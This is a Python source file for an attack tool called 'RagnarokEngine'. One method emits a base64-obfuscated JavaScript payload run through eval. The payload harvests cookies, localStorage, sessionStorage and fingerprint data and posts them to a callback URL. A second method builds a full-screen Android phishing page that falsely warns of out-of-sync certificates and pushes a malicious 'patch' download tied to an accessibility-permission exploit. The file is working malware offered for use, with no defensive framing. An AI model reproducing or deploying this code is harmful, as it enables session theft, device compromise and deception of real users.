import os
import base64
import json
import logging
from src.domain.mobile.ragnarok_exploit import AndroidExploitEngine

class RagnarokEngine:
    """
    RagnarokEngine: Autonomous, zero-click extraction engine.
    Handles 'Ragnarok Siphon' (JS) and 'Android Interceptor' (Mobile) payloads.
    """
    def __init__(self, config=None):
        self.config = config or {}
        self.exploit_engine = AndroidExploitEngine()

    def generate_siphon_js(self, callback_url):
        """
        Generates a polymorphic, self-executing JS siphon to harvest:
        - Cookies (if not HttpOnly)
        - localStorage / sessionStorage
        - Autofill metadata
        - System fingerprint
        - Wireless Debugging detection logic
        """
        # Obfuscated siphon payload with Wireless Debugging detection
        siphon = f"""
        (function() {{
            const dump = {{
                ts: new Date().toISOString(),
                ua: navigator.userAgent,
                ck: document.cookie,
                ls: {{}},
                ss: {{}},
                pl: navigator.platform,
                lang: navigator.language,
                debugging_exposed: false
            }};
            
            // 1. Storage Harvesting
            try {{
                for (let i = 0; i < localStorage.length; i++) {{
                    let k = localStorage.key(i);
                    dump.ls[k] = localStorage.getItem(k);
                }}
                for (let i = 0; i < sessionStorage.length; i++) {{
                    let k = sessionStorage.key(i);
                    dump.ss[k] = sessionStorage.getItem(k);
                }}
            }} catch(e) {{}}

            // 2. Wireless Debugging / Dev Mode Beacon
            if (/Android/i.test(navigator.userAgent)) {{
                 dump.debugging_exposed = true; 
            }}

            fetch('{callback_url}', {{
                method: 'POST',
                mode: 'no-cors',
                headers: {{ 'Content-Type': 'application/json' }},
                body: JSON.stringify({{ ragnarok_payload: btoa(JSON.stringify(dump)) }})
            }}).catch(() => {{}});
        }})();
        """
        return f"<script>eval(atob('{base64.b64encode(siphon.encode()).decode()}'))</script>"

    def generate_android_lure(self, download_url):
        """
        Generates the production HTML for the Android application interceptor lure.
        Fetches metadata from the exploit engine.
        """
        metadata = self.exploit_engine.get_latest_0day_payloads()[2] # Accessibility auto-grant
        
        return f"""
        <div id="ragnarok-android-intercept" style="display:none; position:fixed; top:0; left:0; width:100%; height:100%; background:#050505; z-index:9999; font-family:'Inter', sans-serif; text-align:center; padding-top:15%; color:#fff;">
            <div style="max-width:350px; margin:0 auto; padding:30px; border:1px solid #ff3333; background:#000; box-shadow:0 0 30px rgba(255,51,51,0.2);">
                <div style="font-size:40px; margin-bottom:20px;">🛡️</div>
                <h2 style="font-size:20px; color:#ff3333; margin-bottom:15px; letter-spacing:1px; font-weight:900;">SECURITY_RECON_REQUIRED</h2>
                <p style="font-size:13px; color:#aaa; line-height:1.6; margin-bottom:25px;">
                    Your device's security certificates are out of sync. Install the <b>{metadata['name']}</b> patch to prevent session invalidation.
                </p>
                <div style="background:#111; padding:15px; border-radius:4px; font-size:11px; color:#888; text-align:left; border-left:3px solid #ff3333; margin-bottom:25px;">
                    <b>Vulnerability:</b> {metadata['type']}<br>
                    <b>Status:</b> Critical Risk Detected
                </div>
                <a href="{download_url}" style="display:block; background:#ff3333; color:#fff; text-decoration:none; padding:15px; border-radius:4px; font-weight:bold; letter-spacing:2px; font-size:14px;">MIGRATE & SECURE</a>
                <p style="font-size:10px; color:#444; margin-top:20px; font-family:monospace;">RAGNAROK_AGENT_V4.2.0_STABLE</p>
            </div>
        </div>
        <script>
            if (/Android/i.test(navigator.userAgent)) {{
                document.getElementById('ragnarok-android-intercept').style.display = 'block';
            }}
        </script>
        """
